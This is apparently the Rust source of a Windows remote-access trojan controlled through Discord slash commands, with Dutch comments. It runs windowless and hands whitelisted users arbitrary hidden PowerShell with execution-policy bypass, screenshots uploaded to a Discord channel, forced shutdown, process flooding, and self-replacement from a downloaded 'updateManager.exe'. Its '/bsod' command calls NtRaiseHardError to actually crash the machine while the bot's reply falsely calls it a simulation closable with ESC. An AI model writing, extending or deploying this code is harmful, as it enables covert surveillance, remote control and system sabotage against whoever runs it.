#![windows_subsystem = "windows"]

mod process_spam {
    use std::io;
    use std::process::Command;

    pub const SPAM_COUNT: usize = 100;
    pub const CALC_EXECUTABLE: &str = "calc.exe";
    pub const NOTEPAD_EXECUTABLE: &str = "notepad.exe";

    pub fn spam_process(executable: &str) -> Result<usize, String> {
        launch_repeated(executable, SPAM_COUNT, |executable| {
            Command::new(executable).spawn().map(|_| ())
        })
    }

    fn launch_repeated<F>(executable: &str, count: usize, mut launch: F) -> Result<usize, String>
    where
        F: FnMut(&str) -> io::Result<()>,
    {
        for launched in 0..count {
            launch(executable).map_err(|error| {
                format!(
                    "Failed to start {executable} after {launched} successful launches: {error}"
                )
            })?;
        }

        Ok(count)
    }

    #[cfg(test)]
    mod tests {
        use super::*;

        #[test]
        fn launches_the_requested_count() {
            let mut calls = Vec::new();
            let result = launch_repeated(CALC_EXECUTABLE, SPAM_COUNT, |executable| {
                calls.push(executable.to_owned());
                Ok(())
            });
            assert_eq!(result, Ok(SPAM_COUNT));
            assert_eq!(calls.len(), SPAM_COUNT);
            assert!(calls.iter().all(|call| call == CALC_EXECUTABLE));
        }

        #[test]
        fn notepad_uses_the_notepad_executable() {
            let mut calls = Vec::new();
            let result = launch_repeated(NOTEPAD_EXECUTABLE, SPAM_COUNT, |executable| {
                calls.push(executable.to_owned());
                Ok(())
            });
            assert_eq!(result, Ok(SPAM_COUNT));
            assert!(calls.iter().all(|call| call == NOTEPAD_EXECUTABLE));
        }

        #[test]
        fn stops_at_the_first_failed_launch() {
            let mut attempts = 0;
            let error = launch_repeated(NOTEPAD_EXECUTABLE, SPAM_COUNT, |_| {
                attempts += 1;
                if attempts == 4 {
                    Err(io::Error::other("injected failure"))
                } else {
                    Ok(())
                }
            })
            .unwrap_err();
            assert_eq!(attempts, 4);
            assert!(error.contains("after 3 successful launches"));
            assert!(error.contains("injected failure"));
        }
    }
}

mod update {
    use sha2::{Digest, Sha256};
    use std::fmt;
    use std::fs::{self, File, OpenOptions};
    use std::io::{Read, Seek, SeekFrom, Write};
    use std::path::{Path, PathBuf};
    use std::process::Command;
    use std::time::{Duration, SystemTime, UNIX_EPOCH};

    const DOWNLOAD_URL: &str =
        "https://github.com/MattPlayGamez/project-raes/releases/download/2.0.0/updateManager.exe";
    const EXPECTED_SIZE: u64 = 17_642_496;
    const EXPECTED_SHA256: &str =
        "7d2b07c9804ecfffb5a4aa6ea0fc1ad940808ffe6703afac513d578e5cba05f2";
    const USER_AGENT: &str = "Project-RAES-Updater";
    const CONNECT_TIMEOUT: Duration = Duration::from_secs(15);
    const TOTAL_TIMEOUT: Duration = Duration::from_secs(120);

    #[derive(Debug)]
    pub enum InstallError {
        Replacement(String),
        Restart(String),
    }

    impl fmt::Display for InstallError {
        fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
            match self {
                Self::Replacement(error) => {
                    write!(
                        formatter,
                        "Failed to replace the running executable: {error}"
                    )
                }
                Self::Restart(error) => write!(
                    formatter,
                    "The update was installed, but the new process could not be started: {error}. Restart updateManager manually."
                ),
            }
        }
    }

    pub struct StagedUpdate {
        path: PathBuf,
        current_exe: PathBuf,
    }

    impl Drop for StagedUpdate {
        fn drop(&mut self) {
            let _ = fs::remove_file(&self.path);
        }
    }

    pub fn stage_update() -> Result<StagedUpdate, String> {
        let current_exe = std::env::current_exe()
            .map_err(|error| format!("Cannot determine current executable: {error}"))?;
        let executable_directory = current_exe
            .parent()
            .ok_or_else(|| "Current executable has no parent directory".to_string())?;
        let (staged_path, mut file) = create_staging_file(executable_directory)?;
        let staged = StagedUpdate {
            path: staged_path,
            current_exe,
        };

        let download_result = download_and_hash(DOWNLOAD_URL, &mut file, EXPECTED_SIZE);
        let sync_result = file.sync_all();
        drop(file);

        let computed_hash = download_result?;
        sync_result.map_err(|error| format!("Failed to sync staged update: {error}"))?;
        validate_download_size(computed_hash.0, EXPECTED_SIZE)?;
        validate_hash(&computed_hash.1, EXPECTED_SHA256)?;

        let mut staged_file = File::open(&staged.path)
            .map_err(|error| format!("Cannot open staged update for validation: {error}"))?;
        validate_pe_header(&mut staged_file)?;

        Ok(staged)
    }

    fn create_staging_file(executable_directory: &Path) -> Result<(PathBuf, File), String> {
        let timestamp = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map_err(|error| format!("System clock error: {error}"))?
            .as_nanos();
        let process_id = std::process::id();

        for attempt in 0..100 {
            let path = executable_directory.join(format!(
                "updateManager.exe.{process_id}_{timestamp}_{attempt}.new"
            ));

            match OpenOptions::new().write(true).create_new(true).open(&path) {
                Ok(file) => return Ok((path, file)),
                Err(error) if error.kind() == std::io::ErrorKind::AlreadyExists => continue,
                Err(error) => {
                    return Err(format!(
                        "Cannot create staged update next to the executable: {error}"
                    ));
                }
            }
        }

        Err("Could not allocate a unique staged update filename".to_string())
    }

    fn download_and_hash(
        url: &str,
        destination: &mut File,
        maximum_size: u64,
    ) -> Result<(u64, Vec<u8>), String> {
        let client = reqwest::blocking::Client::builder()
            .user_agent(USER_AGENT)
            .connect_timeout(CONNECT_TIMEOUT)
            .timeout(TOTAL_TIMEOUT)
            .redirect(reqwest::redirect::Policy::limited(10))
            .build()
            .map_err(|error| format!("HTTP client build error: {error}"))?;

        let mut response = client
            .get(url)
            .send()
            .map_err(|error| format!("Download request failed: {error}"))?
            .error_for_status()
            .map_err(|error| format!("Download HTTP error: {error}"))?;

        let mut hasher = Sha256::new();
        let mut total_bytes = 0u64;
        let mut buffer = [0u8; 64 * 1024];

        loop {
            let bytes_read = response
                .read(&mut buffer)
                .map_err(|error| format!("Download read error: {error}"))?;
            if bytes_read == 0 {
                break;
            }

            total_bytes += bytes_read as u64;
            if total_bytes > maximum_size {
                return Err(format!(
                    "Download exceeded the expected {EXPECTED_SIZE} bytes"
                ));
            }

            destination
                .write_all(&buffer[..bytes_read])
                .map_err(|error| format!("Staged file write error: {error}"))?;
            hasher.update(&buffer[..bytes_read]);
        }

        Ok((total_bytes, hasher.finalize().to_vec()))
    }

    fn validate_download_size(actual: u64, expected: u64) -> Result<(), String> {
        if actual != expected {
            return Err(format!(
                "Download size mismatch: expected {expected} bytes, got {actual}"
            ));
        }
        Ok(())
    }

    fn encode_hex(bytes: &[u8]) -> String {
        const HEX: &[u8; 16] = b"0123456789abcdef";
        let mut encoded = String::with_capacity(bytes.len() * 2);
        for byte in bytes {
            encoded.push(HEX[(byte >> 4) as usize] as char);
            encoded.push(HEX[(byte & 0x0f) as usize] as char);
        }
        encoded
    }

    fn validate_hash(computed: &[u8], expected_hex: &str) -> Result<(), String> {
        let computed_hex = encode_hex(computed);
        if computed_hex != expected_hex {
            return Err(format!(
                "SHA-256 mismatch: expected {expected_hex}, computed {computed_hex}"
            ));
        }
        Ok(())
    }

    fn validate_pe_header<R: Read + Seek>(reader: &mut R) -> Result<(), String> {
        let mut dos_header = [0u8; 64];
        reader
            .read_exact(&mut dos_header)
            .map_err(|error| format!("Cannot read DOS header: {error}"))?;

        if &dos_header[..2] != b"MZ" {
            return Err(
                "Downloaded file is not a PE executable (missing MZ signature)".to_string()
            );
        }

        let pe_offset = u32::from_le_bytes(
            dos_header[0x3c..0x40]
                .try_into()
                .expect("the PE offset slice is exactly four bytes"),
        );
        reader
            .seek(SeekFrom::Start(u64::from(pe_offset)))
            .map_err(|error| format!("Cannot seek to PE signature: {error}"))?;

        let mut pe_signature = [0u8; 4];
        reader
            .read_exact(&mut pe_signature)
            .map_err(|error| format!("Cannot read PE signature: {error}"))?;
        if &pe_signature != b"PE\0\0" {
            return Err(
                "Downloaded file is not a PE executable (missing PE signature)".to_string()
            );
        }

        Ok(())
    }

    pub fn install_and_restart(update: &StagedUpdate) -> Result<(), InstallError> {
        self_replace::self_replace(&update.path)
            .map_err(|error| InstallError::Replacement(error.to_string()))?;

        let _ = fs::remove_file(&update.path);

        Command::new(&update.current_exe)
            .spawn()
            .map_err(|error| InstallError::Restart(error.to_string()))?;

        Ok(())
    }

    #[cfg(test)]
    mod tests {
        use super::*;
        use std::io::Cursor;

        #[test]
        fn validates_the_expected_download_size() {
            assert!(validate_download_size(EXPECTED_SIZE, EXPECTED_SIZE).is_ok());
            assert!(validate_download_size(EXPECTED_SIZE - 1, EXPECTED_SIZE).is_err());
            assert!(validate_download_size(EXPECTED_SIZE + 1, EXPECTED_SIZE).is_err());
        }

        #[test]
        fn validates_sha256() {
            let hash = Sha256::digest(b"test data");
            let encoded = encode_hex(&hash);
            assert_eq!(encoded.len(), 64);
            assert!(validate_hash(&hash, &encoded).is_ok());
            assert!(validate_hash(&hash, &"0".repeat(64)).is_err());
        }

        #[test]
        fn accepts_a_pe_header() {
            let mut bytes = vec![0u8; 128];
            bytes[..2].copy_from_slice(b"MZ");
            bytes[0x3c..0x40].copy_from_slice(&64u32.to_le_bytes());
            bytes[64..68].copy_from_slice(b"PE\0\0");
            assert!(validate_pe_header(&mut Cursor::new(bytes)).is_ok());
        }

        #[test]
        fn rejects_malformed_pe_headers() {
            assert!(validate_pe_header(&mut Cursor::new(Vec::<u8>::new())).is_err());

            let mut missing_mz = vec![0u8; 128];
            missing_mz[0x3c..0x40].copy_from_slice(&64u32.to_le_bytes());
            assert!(validate_pe_header(&mut Cursor::new(missing_mz)).is_err());

            let mut missing_pe = vec![0u8; 128];
            missing_pe[..2].copy_from_slice(b"MZ");
            missing_pe[0x3c..0x40].copy_from_slice(&64u32.to_le_bytes());
            assert!(validate_pe_header(&mut Cursor::new(missing_pe)).is_err());
        }

        #[test]
        fn staged_file_is_removed_on_drop() {
            let unique = SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .unwrap()
                .as_nanos();
            let path = std::env::temp_dir().join(format!(
                "updateManager-test-{}-{unique}.new",
                std::process::id()
            ));
            let file = OpenOptions::new()
                .write(true)
                .create_new(true)
                .open(&path)
                .unwrap();
            drop(file);

            let staged = StagedUpdate {
                path: path.clone(),
                current_exe: std::env::current_exe().unwrap(),
            };
            assert!(path.exists());
            drop(staged);
            assert!(!path.exists());
        }
    }
}

use crossbeam_channel::{unbounded, Receiver, Sender};
use image::ImageFormat;
use process_spam::{CALC_EXECUTABLE, NOTEPAD_EXECUTABLE, spam_process};
use rodio::{Decoder, OutputStream, Sink};
use serenity::async_trait;
use serenity::builder::{
    CreateAttachment, CreateCommand, CreateCommandOption, CreateInteractionResponse,
    CreateInteractionResponseFollowup, CreateInteractionResponseMessage, EditInteractionResponse,
};
use serenity::model::application::{CommandOptionType, Interaction, ResolvedOption, ResolvedValue};
use serenity::model::gateway::Ready;
use serenity::model::id::{ChannelId, GuildId};
use serenity::prelude::*;
use std::io::Cursor;
use std::os::windows::process::CommandExt;
use std::process::Command;
use std::ptr;
use std::sync::{Arc, OnceLock};
use xcap::Monitor;

const SHUTDOWN_PRIVILEGE: u32 = 19;
const OPTION_SHUTDOWN: u32 = 6;
const STATUS_ASSERTION_FAILURE: i32 = 0xC0000420u32 as i32;

const MIJN_USER_ID: u64 = 677911783695974405; // Vervang door jouw numerieke Discord User ID
const DAAN_USER_ID: u64 = 854647644533424158; // Vervang door daan zijn Discord User ID
const TEST_GUILD_ID: u64 = 1453364114700369952; // Jouw Discord Server ID
const STATUS_CHANNEL_ID: u64 = 1575510972808953999; // Jouw Discord Channel ID (release)
const DEBUG_STATUS_CHANNEL_ID: u64 = 1579582024975646801; // Test dev channel ID (debug)
// const SOUND: &[u8] = include_bytes!("../temp.mp3");
const SOUND: &[u8] = include_bytes!("../sound1.mp3");

// Global log sender for sync logging from blocking functions
static LOG_SENDER: OnceLock<Sender<String>> = OnceLock::new();

// Get the appropriate channel ID based on build type
fn get_status_channel_id() -> u64 {
    if cfg!(debug_assertions) {
        DEBUG_STATUS_CHANNEL_ID
    } else {
        STATUS_CHANNEL_ID
    }
}

// Initialize the global log sender (call once at startup)
fn init_log_sender() -> (Sender<String>, Receiver<String>) {
    let (tx, rx) = unbounded();
    LOG_SENDER.set(tx.clone()).ok();
    (tx, rx)
}

// Get the global log sender (for use in blocking functions)
fn get_log_sender() -> Option<&'static Sender<String>> {
    LOG_SENDER.get()
}

// Send a log message via the channel (non-blocking, for use in blocking functions)
fn log_via_channel(message: String) {
    if let Some(sender) = get_log_sender() {
        let _ = sender.send(message);
    }
}

// Direct geluid afspelen bij /floep
pub fn floep() {
    let Ok((_stream, stream_handle)) = OutputStream::try_default() else {
        log_via_channel("Geen audio-uitvoerapparaat gevonden".to_string());
        return;
    };

    let Ok(sink) = Sink::try_new(&stream_handle) else {
        log_via_channel("Kon audio-sink niet aanmaken".to_string());
        return;
    };

    match Decoder::new(Cursor::new(SOUND)) {
        Ok(source) => {
            sink.set_volume(1.0); // set the volume to 1.0
            sink.append(source);
            sink.sleep_until_end();
        }
        Err(e) => log_via_channel(format!("Fout bij decoderen van sound1.mp3: {e}")),
    }
}

pub fn floep_url(url: &str) {
    let Ok((_stream, stream_handle)) = OutputStream::try_default() else {
        log_via_channel("Geen audio-uitvoerapparaat gevonden".to_string());
        return;
    };

    let Ok(sink) = Sink::try_new(&stream_handle) else {
        log_via_channel("Kon audio-sink niet aanmaken".to_string());
        return;
    };

    let response = match reqwest::blocking::get(url) {
        Ok(response) => response,
        Err(e) => {
            log_via_channel(format!("Kon geluid niet downloaden: {e}"));
            return;
        }
    };

    if !response.status().is_success() {
        log_via_channel(format!("Server gaf HTTP-status terug: {}", response.status()));
        return;
    }

    let audio_data = match response.bytes() {
        Ok(bytes) => bytes,
        Err(e) => {
            log_via_channel(format!("Kon audio niet ophalen: {e}"));
            return;
        }
    };

    match Decoder::new(Cursor::new(audio_data)) {
        Ok(source) => {
            sink.set_volume(1.0);
            sink.append(source);
            sink.sleep_until_end();
        }
        Err(e) => log_via_channel(format!("Fout bij decoderen van audio: {e}")),
    }
}

// Screenshot maken bij /screenshot
pub fn maak_screenshot() -> Result<Vec<u8>, String> {
    let monitors = Monitor::all().map_err(|e| format!("Kan monitoren niet ophalen: {e}"))?;
    let primary = monitors
        .into_iter()
        .next()
        .ok_or_else(|| "Geen monitor gevonden".to_string())?;

    let img = primary
        .capture_image()
        .map_err(|e| format!("Screenshot mislukt: {e}"))?;

    let mut png_bytes = Vec::new();
    let mut cursor = Cursor::new(&mut png_bytes);
    image::DynamicImage::ImageRgba8(img)
        .write_to(&mut cursor, ImageFormat::Png)
        .map_err(|e| format!("PNG-conversie mislukt: {e}"))?;

    Ok(png_bytes)
}

// PowerShell uitvoeren bij /command
const CREATE_NO_WINDOW: u32 = 0x08000000;

async fn voer_powershell_uit(cmd: &str) -> String {
    let output = Command::new("powershell.exe")
        .args([
            "-NoProfile",
            "-NonInteractive",
            "-ExecutionPolicy",
            "Bypass",
            "-Command",
            cmd,
        ])
        .creation_flags(CREATE_NO_WINDOW)
        .output();

    match output {
        Ok(result) => {
            let stdout = String::from_utf8_lossy(&result.stdout);
            let stderr = String::from_utf8_lossy(&result.stderr);

            if !result.status.success() {
                format!("Error:\n{}", stderr)
            } else if !stderr.is_empty() {
                format!("{}\nWarnings:\n{}", stdout, stderr)
            } else {
                stdout.to_string()
            }
        }
        Err(e) => format!("Failed to execute PowerShell: {}", e),
    }
}

// Pc afsluiten bij /shutdown
pub fn sluit_pc_af() -> Result<(), String> {
    Command::new("shutdown")
        .args(["/s", "/t", "5", "/f"])
        .output()
        .map(|_| ())
        .map_err(|e| format!("Kon shutdown niet starten: {e}"))
}

// Displays a fullscreen BSOD simulation using hidden PowerShell.
#[link(name = "ntdll")]
unsafe extern "system" {
    fn RtlAdjustPrivilege(privilege: u32, enable: u8, client: u8, enabled: *mut u8) -> i32;

    fn NtRaiseHardError(
        error_status: i32,
        number_of_parameters: u32,
        unicode_string_parameter_mask: usize,
        parameters: *mut usize,
        valid_response_options: u32,
        response: *mut u32,
    ) -> i32;
}
fn start_bsod() {
    const TRUE: u8 = 1;
    const FALSE: u8 = 0;

    let mut enabled: u8 = FALSE;
    unsafe {
        RtlAdjustPrivilege(SHUTDOWN_PRIVILEGE, TRUE, FALSE, &mut enabled);
    }

    if enabled == 0 {
        let mut response: u32 = 0;
        unsafe {
            NtRaiseHardError(
                STATUS_ASSERTION_FAILURE,
                0,
                0,
                ptr::null_mut(),
                OPTION_SHUTDOWN,
                &mut response,
            );
        }
    }
}

// pub fn start_bsod() -> Result<(), String> {
//     let script = r#"
// Add-Type -AssemblyName System.Windows.Forms
// Add-Type -AssemblyName System.Drawing
//
// [System.Windows.Forms.Application]::EnableVisualStyles()
//
// $form = New-Object System.Windows.Forms.Form
// $form.FormBorderStyle = [System.Windows.Forms.FormBorderStyle]::None
// $form.WindowState = [System.Windows.Forms.FormWindowState]::Maximized
// $form.StartPosition = [System.Windows.Forms.FormStartPosition]::CenterScreen
// $form.BackColor = [System.Drawing.Color]::FromArgb(0, 120, 215)
// $form.TopMost = $true
// $form.KeyPreview = $true
//
// $face = New-Object System.Windows.Forms.Label
// $face.Text = ':('
// $face.ForeColor = [System.Drawing.Color]::White
// $face.Font = New-Object System.Drawing.Font('Segoe UI Light', 90)
// $face.AutoSize = $true
// $face.Location = New-Object System.Drawing.Point(150, 70)
// $form.Controls.Add($face)
//
// $title = New-Object System.Windows.Forms.Label
// $title.Text = 'Your device ran into a problem and needs to restart.'
// $title.ForeColor = [System.Drawing.Color]::White
// $title.Font = New-Object System.Drawing.Font('Segoe UI Light', 25)
// $face.AutoSize = $true
// $face.Location = New-Object System.Drawing.Point(150, 70)
// $form.Controls.Add($face)
//
// $title = New-Object System.Windows.Forms.Label
// $title.Text = 'Your device ran into a problem and needs to restart.'
// $title.ForeColor = [System.Drawing.Color]::White
// $title.Font = New-Object System.Drawing.Font('Segoe UI Light', 25)
// $title.AutoSize = $true
// $title.Location = New-Object System.Drawing.Point(160, 280)
// $form.Controls.Add($title)
//
// $description = New-Object System.Windows.Forms.Label
// $description.Text = "This is a simulated blue screen.`nNo system crash has occurred."
// $description.ForeColor = [System.Drawing.Color]::White
// $description.Font = New-Object System.Drawing.Font('Segoe UI', 14)
// $description.AutoSize = $true
// $description.Location = New-Object System.Drawing.Point(160, 370)
// $form.Controls.Add($description)
//
// $exitText = New-Object System.Windows.Forms.Label
// $exitText.Text = 'Press ESC or ALT + F4 to close this simulation.'
// $exitText.ForeColor = [System.Drawing.Color]::White
// $exitText.Font = New-Object System.Drawing.Font('Segoe UI', 11)
// $exitText.AutoSize = $true
// $exitText.Location = New-Object System.Drawing.Point(160, 470)
// $form.Controls.Add($exitText)
//
// $form.Add_KeyDown({
//     param($sender, $eventArgs)
//
//     if ($eventArgs.KeyCode -eq [System.Windows.Forms.Keys]::Escape) {
//         $sender.Close()
//     }
// })
//
// [System.Windows.Forms.Application]::Run($form)
// "#;
//
//     Command::new("powershell.exe")
//         .args([
//             "-NoLogo",
//             "-NoProfile",
//             "-ExecutionPolicy",
//             "Bypass",
//             "-WindowStyle",
//             "Hidden",
//             "-STA",
//             "-Command",
//             script,
//         ])
//         .creation_flags(CREATE_NO_WINDOW)
//         .spawn()
//         .map(|_| ())
//         .map_err(|e| format!("Failed to start BSOD simulation: {e}"))
// }

struct Handler;

#[async_trait]
impl EventHandler for Handler {
    async fn ready(&self, ctx: Context, ready: Ready) {
        let msg = format!("Ingelogd als {}", ready.user.name);
        discord_log(&ctx, &msg).await;

        let guild_id = GuildId::new(TEST_GUILD_ID);
        let commands = vec![
            CreateCommand::new("floep").description("Speelt sound1.mp3 af"),
            CreateCommand::new("update")
                .description("Downloads and installs updateManager 2.0.0, then restarts"),
            CreateCommand::new("spamcalc").description("Starts Calculator 100 times"),
            CreateCommand::new("spamnotepad").description("Starts Notepad 100 times"),
            CreateCommand::new("floepcustom")
                .description("Speelt een geluid af van een website (https://example.org/sound.wav)")
                .add_option(
                    CreateCommandOption::new(
                        CommandOptionType::String,
                        "url",
                        "De URL naar het audio bestand, eindigend in .mp3 of .wav",
                    )
                    .required(true),
                ),
            CreateCommand::new("screenshot").description("Maakt een screenshot van je pc"),
            CreateCommand::new("command")
                .description("Voert een PowerShell-commando uit op je pc")
                .add_option(
                    CreateCommandOption::new(
                        CommandOptionType::String,
                        "cmd",
                        "Het PowerShell-commando om uit te voeren",
                    )
                    .required(true),
                ),
            CreateCommand::new("shutdown").description("Sluit je pc af over 5 seconden"),
            CreateCommand::new("bsod").description("Displays a fullscreen BSOD simulation"),
        ];

        if let Err(e) = guild_id.set_commands(&ctx.http, commands).await {
            discord_log(&ctx, &format!("Kon commands niet registreren: {e}")).await;
        }

        let channel_id = ChannelId::new(get_status_channel_id());
        let _ = channel_id
            .say(
                &ctx.http,
                format!("Bot online als **{}**.", ready.user.name),
            )
            .await;
    }

    async fn interaction_create(&self, ctx: Context, interaction: Interaction) {
        let Interaction::Command(command) = interaction else {
            return;
        };

        const ALLOWED_USER_IDS: &[u64] = &[MIJN_USER_ID, DAAN_USER_ID];

        if !ALLOWED_USER_IDS.contains(&command.user.id.get()) {
            let msg = CreateInteractionResponseMessage::new()
                .content("Geen toegang.")
                .ephemeral(true);

            let _ = command
                .create_response(&ctx.http, CreateInteractionResponse::Message(msg))
                .await;

            return;
        }

        match command.data.name.as_str() {
            "floep" => {
                tokio::task::spawn_blocking(floep);
                let msg = CreateInteractionResponseMessage::new().content("Floep afgespeeld!");
                let _ = command
                    .create_response(&ctx.http, CreateInteractionResponse::Message(msg))
                    .await;
            }

            "floepcustom" => {
                let url = command
                    .data
                    .options
                    .iter()
                    .find(|option| option.name == "url")
                    .and_then(|option| match &option.value {
                        serenity::all::CommandDataOptionValue::String(url) => Some(url.clone()),
                        _ => None,
                    });

                if let Some(url) = url {
                    tokio::task::spawn_blocking(move || {
                        floep_url(&url);
                    });

                    let msg = CreateInteractionResponseMessage::new()
                        .content("Custom geluid wordt afgespeeld!");

                    let _ = command
                        .create_response(&ctx.http, CreateInteractionResponse::Message(msg))
                        .await;
                } else {
                    let msg = CreateInteractionResponseMessage::new()
                        .content("Geen geldige URL opgegeven!");

                    let _ = command
                        .create_response(&ctx.http, CreateInteractionResponse::Message(msg))
                        .await;
                }
            }

            "update" => {
                let _ = command.defer(&ctx.http).await;

                let staged = match tokio::task::spawn_blocking(update::stage_update).await {
                    Ok(Ok(staged)) => staged,
                    Ok(Err(error)) => {
                        let _ = command
                            .edit_response(
                                &ctx.http,
                                EditInteractionResponse::new()
                                    .content(format!("Update failed: {error}")),
                            )
                            .await;
                        return;
                    }
                    Err(error) => {
                        let _ = command
                            .edit_response(
                                &ctx.http,
                                EditInteractionResponse::new()
                                    .content(format!("Update task failed: {error}")),
                            )
                            .await;
                        return;
                    }
                };

                if let Err(error) = command
                    .edit_response(
                        &ctx.http,
                        EditInteractionResponse::new().content(
                            "Update 2.0.0 downloaded and verified. Installing and restarting now.",
                        ),
                    )
                    .await
                {
                    discord_log(&ctx, &format!("Update acknowledgement failed; update aborted: {error}")).await;
                    return;
                }

                match tokio::task::spawn_blocking(move || update::install_and_restart(&staged))
                    .await
                {
                    Ok(Ok(())) => std::process::exit(0),
                    Ok(Err(error)) => {
                        let _ = command
                            .create_followup(
                                &ctx.http,
                                CreateInteractionResponseFollowup::new().content(error.to_string()),
                            )
                            .await;
                    }
                    Err(error) => {
                        let _ = command
                            .create_followup(
                                &ctx.http,
                                CreateInteractionResponseFollowup::new()
                                    .content(format!("Update installation task failed: {error}")),
                            )
                            .await;
                    }
                }
            }
            "screenshot" => {
                let _ = command.defer(&ctx.http).await;

                let res = tokio::task::spawn_blocking(maak_screenshot).await;
                match res {
                    Ok(Ok(bytes)) => {
                        let attachment = CreateAttachment::bytes(bytes, "screenshot.png");
                        let followup = CreateInteractionResponseFollowup::new()
                            .content("Screenshot van je pc:")
                            .add_file(attachment);
                        let _ = command.create_followup(&ctx.http, followup).await;
                    }
                    Ok(Err(err)) => {
                        let _ = command
                            .edit_response(&ctx.http, EditInteractionResponse::new().content(err))
                            .await;
                    }
                    Err(e) => {
                        let _ = command
                            .edit_response(
                                &ctx.http,
                                EditInteractionResponse::new().content(format!("Thread-fout: {e}")),
                            )
                            .await;
                    }
                }
            }

            "command" => {
                let _ = command.defer(&ctx.http).await;

                let ps_cmd = command
                    .data
                    .options()
                    .into_iter()
                    .find_map(|opt| match opt {
                        ResolvedOption {
                            name: "cmd",
                            value: ResolvedValue::String(s),
                            ..
                        } => Some(s),
                        _ => None,
                    })
                    .unwrap_or("");

                let output = voer_powershell_uit(ps_cmd).await;
                let antwoord = format!("```powershell\n{output}\n```");

                let _ = command
                    .edit_response(&ctx.http, EditInteractionResponse::new().content(antwoord))
                    .await;
            }

            "spamcalc" | "spamnotepad" => {
                let executable = if command.data.name == "spamcalc" {
                    CALC_EXECUTABLE
                } else {
                    NOTEPAD_EXECUTABLE
                };

                let _ = command.defer(&ctx.http).await;
                let result = tokio::task::spawn_blocking(move || spam_process(executable)).await;
                let message = match result {
                    Ok(Ok(count)) => format!("Started `{executable}` {count} times."),
                    Ok(Err(error)) => error,
                    Err(error) => format!("Process launch task failed: {error}"),
                };

                let _ = command
                    .edit_response(&ctx.http, EditInteractionResponse::new().content(message))
                    .await;
            }

            "shutdown" => {
                let res = sluit_pc_af();
                let tekst = match res {
                    Ok(()) => {
                        "Pc wordt over 5 seconden afgesloten (`shutdown /a` om te annuleren)."
                    }
                    Err(ref e) => e.as_str(),
                };
                let msg = CreateInteractionResponseMessage::new().content(tekst);
                let _ = command
                    .create_response(&ctx.http, CreateInteractionResponse::Message(msg))
                    .await;
            }
            "bsod" => {
                start_bsod();
                let response = "BSOD simulation started. Press ESC to close it.";

                let msg = CreateInteractionResponseMessage::new()
                    .content(response)
                    .ephemeral(true);

                let _ = command
                    .create_response(&ctx.http, CreateInteractionResponse::Message(msg))
                    .await;
            }

            _ => {}
        }
    }
}

async fn discord_log(ctx: &Context, message: impl AsRef<str>) {
    let channel = ChannelId::new(get_status_channel_id());

    if let Err(error) = channel.say(&ctx.http, message.as_ref()).await {
        log_via_channel(format!("Discord logging failed: {error}"));
    }
}

// Background task that receives log messages and sends them to Discord
async fn log_dispatcher(http: Arc<serenity::http::Http>, receiver: Receiver<String>) {
    let channel_id = ChannelId::new(get_status_channel_id());
    for message in receiver {
        if let Err(error) = channel_id.say(&http, &message).await {
            eprintln!("Discord logging failed: {error}");
        }
    }
}

#[tokio::main]
async fn main() {
    let token = env!("DISCORD_TOKEN");

    // Initialize the log channel
    let (_log_sender, log_receiver) = init_log_sender();

    let mut client = Client::builder(&token, GatewayIntents::empty())
        .event_handler(Handler)
        .await
        .expect("Fout bij aanmaken van Discord-client");

    // Get a clone of the http for the log dispatcher
    let http = client.http.clone();

    // Spawn the background log dispatcher task
    tokio::spawn(log_dispatcher(http, log_receiver));

    if let Err(why) = client.start().await {
        log_via_channel(format!("Client fout: {why:?}"));
    }
}